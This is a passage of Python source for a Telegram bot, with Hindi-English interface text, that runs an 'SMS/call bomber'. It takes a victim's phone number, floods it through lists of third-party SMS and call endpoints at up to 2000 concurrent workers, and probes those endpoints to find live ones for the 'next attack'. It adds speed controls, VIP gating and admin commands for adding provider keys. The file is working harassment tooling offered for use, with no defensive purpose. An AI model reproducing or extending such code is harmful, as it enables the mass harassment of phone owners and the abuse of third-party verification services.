        await edit_msg(chat_id, msg_id, "🧪 " + bold("DIAG CHAL RAHA HAI") + "\nEndpoint test ho rahe hain… 15-40 sec")
        res = {"sms": [], "call": []}

        async def test_one(sess, kind, svc):
            try:
                method, url, kwargs = build_request(svc, num)
                async with sess.request(method, url, timeout=aiohttp.ClientTimeout(total=10), **kwargs) as r:
                    code = r.status
                    body = (await r.text(errors="ignore"))[:3000]
            except Exception:
                code, body = 0, ""
            ok, why = judge(svc, code, body)
            res[kind].append((svc.get("name") or urlparse(svc["url"]).netloc, ok, code, why))

        conn = aiohttp.TCPConnector(ssl=False, limit=100)
        async with aiohttp.ClientSession(connector=conn, timeout=aiohttp.ClientTimeout(total=30), trust_env=True) as sess:
            sem = asyncio.Semaphore(40)

            async def run(k, s):
                async with sem:
                    await test_one(sess, k, s)

            await asyncio.gather(*[run("sms", s) for s in SERVICES["sms"]],
                                 *[run("call", s) for s in SERVICES["call"]])
        sms_ok = [n for n, ok, c, w in res["sms"] if ok]
        call_ok = [n for n, ok, c, w in res["call"] if ok]
        # remember diag hits so next attack starts from live ones
        for k, lst in (("sms", SERVICES["sms"]), ("call", SERVICES["call"])):
            byname = {(s.get("name") or urlparse(s["url"]).netloc): s["url"] for s in lst}
            for n, ok, c, w in res[k]:
                u = byname.get(n)
                if u and ok:
                    a = ALIVE[k].setdefault(u, {"ok": 0, "fail": 0})
                    a["ok"] = a.get("ok", 0) + 1
                    a["ts"] = int(time.time())
        save_alive()
        c200 = sum(1 for n, ok, c, w in res["sms"] if c == 200)
        c403 = sum(1 for n, ok, c, w in res["sms"] if c == 403)
        cerr = sum(1 for n, ok, c, w in res["sms"] if c == 0)
        txt = (
            "🧪 " + bold("DIAG RESULT") + "\n" + LINE + "\n"
            "💬 %s : %s / %s\n"
            "📞 %s : %s / %s\n"
            "%s\n"
            "✅ %s : %s\n"
            "❌ %s : %s\n"
            "%s\n"
            "📊 SMS 200:%s · 403:%s · err:%s\n"
            "%s"
        ) % (
            bold("SMS OK"), bold(str(len(sms_ok))), bold(str(len(SERVICES["sms"]))),
            bold("CALL OK"), bold(str(len(call_ok))), bold(str(len(SERVICES["call"]))),
            LINE, bold("LIVE SMS"), "<code>" + (", ".join(sms_ok[:12]) or "-") + "</code>",
            bold("LIVE CALL"), "<code>" + (", ".join(call_ok[:10]) or "-") + "</code>",
            LINE, bold(str(c200)), bold(str(c403)), bold(str(cerr)), LINE,
        )
        await edit_msg(chat_id, msg_id, txt, kb_back_only())
    except Exception:
        log_err("diag")
        await edit_msg(chat_id, msg_id, "❌ DIAG error — crash.log dekho", kb_back_only())
    finally:
        DIAG_BUSY.discard(chat_id)


# ───────────────────────── router ─────────────────────────
def kb_main_keyboard():
    return kb_main()


async def show_menu(chat_id, msg_id):
    txt = main_menu_text(chat_id)
    if msg_id:
        ok = await edit_msg(chat_id, msg_id, txt, kb_main())
        if ok:
            return
    await send_msg(chat_id, txt, kb_main())


async def on_callback(cq):
    chat_id = cq["message"]["chat"]["id"]
    msg_id = cq["message"]["message_id"]
    data = cq.get("data") or ""
    s = st(chat_id)
    try:
        if data == "menu":
            await answer_cb(cq["id"])
            await show_menu(chat_id, msg_id)
            return

        if data == "help":
            await answer_cb(cq["id"])
            await edit_msg(chat_id, msg_id, help_text(), kb_back_only())
            return

        if data == "diag":
            await answer_cb(cq["id"], "Diag chalu…")
            await do_diag(chat_id, msg_id)
            return

        if data == "status":
            await answer_cb(cq["id"])
            atk = s.get("attack")
            if atk is None:
                await show_menu(chat_id, msg_id)
            else:
                await edit_msg(chat_id, msg_id, atk.dash_text(), kb_running(atk.kind))
            return

        if data.startswith("go:"):
            kind = data.split(":", 1)[1]
            s["kind"] = kind
            await answer_cb(cq["id"])
            s["await"] = True
            await edit_msg(chat_id, msg_id, ask_number_text(kind), kb_back_only())
            return

        if data == "speed:view":
            await answer_cb(cq["id"])
            kind = s.get("kind") or "sms"
            await edit_msg(chat_id, msg_id, speed_box_text(kind, chat_id), kb_speed(kind))
            return

        if data.startswith("speed:"):
            kind = data.split(":", 1)[1]
            s["kind"] = kind
            await answer_cb(cq["id"])
            await edit_msg(chat_id, msg_id, speed_box_text(kind, chat_id), kb_speed(kind))
            return

        if data.startswith("spd:"):
            _, kind, key = data.split(":")
            s["kind"] = kind
            s["speed"] = key
            atk = s.get("attack")
            if atk is not None and not atk.stop_flag:
                atk.speed_key = key
                atk.rate = SPEED_MAP[key][2]
                atk.label = SPEED_MAP[key][1]
                atk.workers = min(2000, max(200, int(atk.rate * 1.5)))
                await answer_cb(cq["id"], "Speed: %s (%s/s)" % (SPEED_MAP[key][1], SPEED_MAP[key][2]))
                await edit_msg(chat_id, msg_id, atk.dash_text(), kb_running(kind))
            else:
                await answer_cb(cq["id"], "Speed set: %s (%s/s)" % (SPEED_MAP[key][1], SPEED_MAP[key][2]))
                await edit_msg(chat_id, msg_id, ready_box_text(kind, chat_id), kb_ready(kind))
            return

        if data.startswith("start:"):
            kind = data.split(":", 1)[1]
            await answer_cb(cq["id"], "BOMBER ON…")
            await do_start(chat_id, kind, msg_id)
            return

        if data.startswith("stop:"):
            kind = data.split(":", 1)[1]
            await answer_cb(cq["id"], "Stopped")
            await do_stop(chat_id, kind, msg_id)
            return

        if data.startswith("status:"):
            atk = s.get("attack")
            await answer_cb(cq["id"])
            if atk is None:
                await show_menu(chat_id, msg_id)
            else:
                await edit_msg(chat_id, msg_id, atk.dash_text(), kb_running(atk.kind))
            return

        await answer_cb(cq["id"])
    except Exception:
        log_err("on_callback")


def parse_number(text):
    t = "".join(ch for ch in text if ch.isdigit() or ch == "+")
    t = t.lstrip("+")
    if 10 <= len(t) <= 15:
        if len(t) == 10:
            t = "91" + t          # default india
        return t
    return None


async def on_message(msg):
    chat_id = msg["chat"]["id"]
    text = (msg.get("text") or "").strip()
    s = st(chat_id)
    try:
        if CONFIG.get("vip_only") and not is_vip(chat_id) and not text.startswith("/vip"):
            await send_msg(chat_id, "🔒 " + bold("VIP ONLY") + "\nAccess admin se lo.", kb_back_only())
            return
        # bottom reply-keyboard button texts
        if text in (REPLY_BTNS["sms"], REPLY_BTNS["call"], REPLY_BTNS["speed"],
                    REPLY_BTNS["stats"], REPLY_BTNS["diag"], REPLY_BTNS["help"]):
            if text == REPLY_BTNS["sms"]:
                s["kind"] = "sms"
                s["await"] = True
                await send_msg(chat_id, ask_number_text("sms"), kb_back_only())
            elif text == REPLY_BTNS["call"]:
                s["kind"] = "call"
                s["await"] = True
                await send_msg(chat_id, ask_number_text("call"), kb_back_only())
            elif text == REPLY_BTNS["speed"]:
                kind = s.get("kind") or "sms"
                await send_msg(chat_id, speed_box_text(kind, chat_id), kb_speed(kind))
            elif text == REPLY_BTNS["stats"]:
                atk = s.get("attack")
                if atk:
                    await send_msg(chat_id, atk.dash_text(), kb_running(atk.kind))
                else:
                    await send_msg(chat_id, main_menu_text(chat_id), kb_main())
            elif text == REPLY_BTNS["diag"]:
                m = await send_msg(chat_id, "🧪 DIAG start…")
                if m:
                    await do_diag(chat_id, m)
            else:
                await send_msg(chat_id, help_text(), kb_back_only())
            return

        # commands
        if text.startswith("/start") or text.startswith("/menu"):
            await send_msg(chat_id, main_menu_text(chat_id), kb_main(), reply_kbd=True)
            return
        if text.startswith("/help"):
            await send_msg(chat_id, help_text(), kb_back_only())
            return
        if text.startswith("/bomb"):
            s["kind"] = "sms"
            s["await"] = True
            await send_msg(chat_id, ask_number_text("sms"), kb_back_only())
            return
        if text.startswith("/call"):
            s["kind"] = "call"
            s["await"] = True
            await send_msg(chat_id, ask_number_text("call"), kb_back_only())
            return
        if text.startswith("/stop"):
            atk = s.get("attack")
            if atk:
                atk.stop()
                s["attack"] = None
                await send_msg(chat_id, "🔴 " + bold("BOMBER STOP") + "\n📊 Sent: %s · Hit: %s" % (atk.sent, atk.hit), kb_main())
            else:
                await send_msg(chat_id, "Koi bomber chal nahi raha.", kb_main())
            return
        if text.startswith("/status"):
            atk = s.get("attack")
            if atk:
                await send_msg(chat_id, atk.dash_text(), kb_running(atk.kind))
            else:
                await send_msg(chat_id, main_menu_text(chat_id), kb_main())
            return
        if text.startswith("/speed"):
            kind = s.get("kind") or "sms"
            await send_msg(chat_id, speed_box_text(kind, chat_id), kb_speed(kind))
            return
        if text.startswith("/diag"):
            m = await send_msg(chat_id, "🧪 DIAG start…")
            if m:
                await do_diag(chat_id, m)
            return

        # vip commands
        if text.startswith("/vipadd") or text.startswith("/vipdel") or text.startswith("/viplist"):
            if not is_admin(chat_id):
                await send_msg(chat_id, "🔒 Admin only.", kb_back_only()); return
            parts = text.split(None, 1)
            if text.startswith("/viplist"):
                await send_msg(chat_id, "👥 VIP: " + (", ".join(str(x) for x in CONFIG.get("vip_users") or []) or "-"), kb_back_only())
            elif len(parts) == 2:
                uid = parts[1].strip()
                vu = [str(x) for x in (CONFIG.get("vip_users") or [])]
                if text.startswith("/vipadd") and uid not in vu:
                    vu.append(uid)
                if text.startswith("/vipdel") and uid in vu:
                    vu.remove(uid)
                CONFIG["vip_users"] = vu; save_config()
                await send_msg(chat_id, "👥 VIP: " + (", ".join(vu) or "-"), kb_back_only())
            return
        if text.startswith("/vipmode"):
            if not is_admin(chat_id):
                await send_msg(chat_id, "🔒 Admin only.", kb_back_only()); return
            CONFIG["vip_only"] = not CONFIG.get("vip_only", False); save_config()
            await send_msg(chat_id, "🔐 VIP mode: " + ("ON" if CONFIG["vip_only"] else "OFF"), kb_back_only())
            return

        # admin commands
        if text.startswith("/providers"):
            rows = providers.status_list()
            lines = ["🔌 " + bold("PROVIDERS") + " (" + str(len(rows)) + ")"]
            for name, en, kc, ok, fail in rows[:30]:
                lines.append(("🟢 " if en else "⚪ ") + "%s · keys:%d · ok:%d fail:%d" % (name, kc, ok, fail))
            lines.append("\n" + bold("On/Off") + ": /pon <id> · /poff <id> · " + bold("Add key") + ": /addkey <id> <key>")
            await send_msg(chat_id, "\n".join(lines), kb_back_only())
            return
        if text.startswith("/pon ") or text.startswith("/poff "):
            if not is_admin(chat_id):
                await send_msg(chat_id, "🔒 Admin only.", kb_back_only()); return
            parts = text.split(None, 1)
            if len(parts) == 2:
                on = parts[0] == "/pon"
                providers.save_enabled(parts[1].strip(), on)
                load_services()
                await send_msg(chat_id, ("🟢 ON: " if on else "⚪ OFF: ") + parts[1].strip(), kb_back_only())
            return
        if text.startswith("/addkey"):
            if not is_admin(chat_id):
                await send_msg(chat_id, "🔒 Admin only.", kb_back_only()); return
            parts = text.split(None, 2)
            if len(parts) == 3:
                ok = providers.add_key(parts[1].strip(), parts[2].strip())
                load_services()
                await send_msg(chat_id, ("✅ Key added: " if ok else "❌ Provider not found: ") + parts[1].strip(), kb_back_only())
            else:
                await send_msg(chat_id, "Usage: /addkey <provider_id> <key>", kb_back_only())
            return
        if text.startswith("/setrate"):
            if not is_admin(chat_id):
                await send_msg(chat_id, "🔒 Admin only.", kb_back_only()); return
            parts = text.split(None, 1)
            if len(parts) == 2 and parts[1].strip().isdigit():
                CONFIG["rate_limit"] = int(parts[1].strip()); save_config()
                await send_msg(chat_id, "⏳ Rate limit: %d sec" % CONFIG["rate_limit"], kb_back_only())
            return
        if text.startswith("/setadmin"):
            parts = text.split(None, 1)
            if len(parts) == 2 and parts[1].strip().lstrip("-").isdigit() and is_admin(chat_id):
                CONFIG["admin_id"] = int(parts[1].strip()); save_config()
                await send_msg(chat_id, "👑 Admin set: <code>%d</code>" % CONFIG["admin_id"], kb_back_only())
            return
        if text.startswith("/on"):
            if not is_admin(chat_id):
                await send_msg(chat_id, "🔒 Admin only.", kb_back_only()); return
            CONFIG["global_on"] = True; save_config()
            await send_msg(chat_id, "🟢 " + bold("SERVICE ON"), kb_main()); return
        if text.startswith("/off"):
            if not is_admin(chat_id):
                await send_msg(chat_id, "🔒 Admin only.", kb_back_only()); return
            CONFIG["global_on"] = False; save_config()
            await send_msg(chat_id, "🔴 " + bold("SERVICE OFF"), kb_main()); return

        # number input
        num = parse_number(text)
        if num:
            s["number"] = num
            s["await"] = False
            kind = s.get("kind") or "sms"
            await send_msg(chat_id, speed_box_text(kind, chat_id), kb_speed(kind))
            return

        await send_msg(chat_id, "❓ Samajh nahi aaya. /start dabao — menu nikal aayega.", kb_main())
    except Exception:
        log_err("on_message")


# ───────────────────────── polling ─────────────────────────
async def poll_loop():
    offset = 0
    me = await tg("getMe")
    if not isinstance(me, dict) or not me.get("ok"):
        print("getMe failed — token check karo:", str(me)[:200])
        return
    print("bot started:", (me.get("result") or {}).get("username"))
    while True:
        try:
            r = await tg("getUpdates", {"offset": offset, "timeout": 25,
                                        "allowed_updates": ["message", "callback_query"]}, timeout=40)
            if not isinstance(r, dict) or not r.get("ok"):
                await asyncio.sleep(3)
                continue
            for u in r.get("result") or []:
                offset = u["update_id"] + 1
                if "message" in u:
                    asyncio.create_task(on_message(u["message"]))
                elif "callback_query" in u:
                    asyncio.create_task(on_callback(u["callback_query"]))
        except Exception:
            log_err("poll")
            await asyncio.sleep(3)


async def main():
    load_config()
    load_services()
    load_alive()
    print("services: sms=%d call=%d | alive_sms=%d alive_call=%d" %
          (len(SERVICES["sms"]), len(SERVICES["call"]), len(ALIVE["sms"]), len(ALIVE["call"])))
    if not TOKEN:
        print("token.txt me token daalo")
        return
    await poll_loop()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
    except Exception:
        log_err("main")
